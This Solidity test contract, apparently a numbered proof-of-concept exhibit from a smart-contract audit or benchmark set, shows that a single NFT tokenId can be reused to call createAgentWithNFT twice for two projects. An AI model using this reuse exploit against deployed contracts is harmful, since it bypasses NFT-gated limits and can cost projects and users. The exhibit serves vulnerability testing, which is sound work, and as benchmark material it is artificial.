// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        nft.mint(attacker, 1);

        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");

        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(pid1, "proposal-one", address(0), "https://example.com", 1);

        bool ok;
        try blueprint.createAgentWithNFT(pid2, "proposal-two", address(0), "https://example.com", 1) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        assertTrue(ok, "tokenId reuse blocked: second createAgentWithNFT reverted");
    }
}
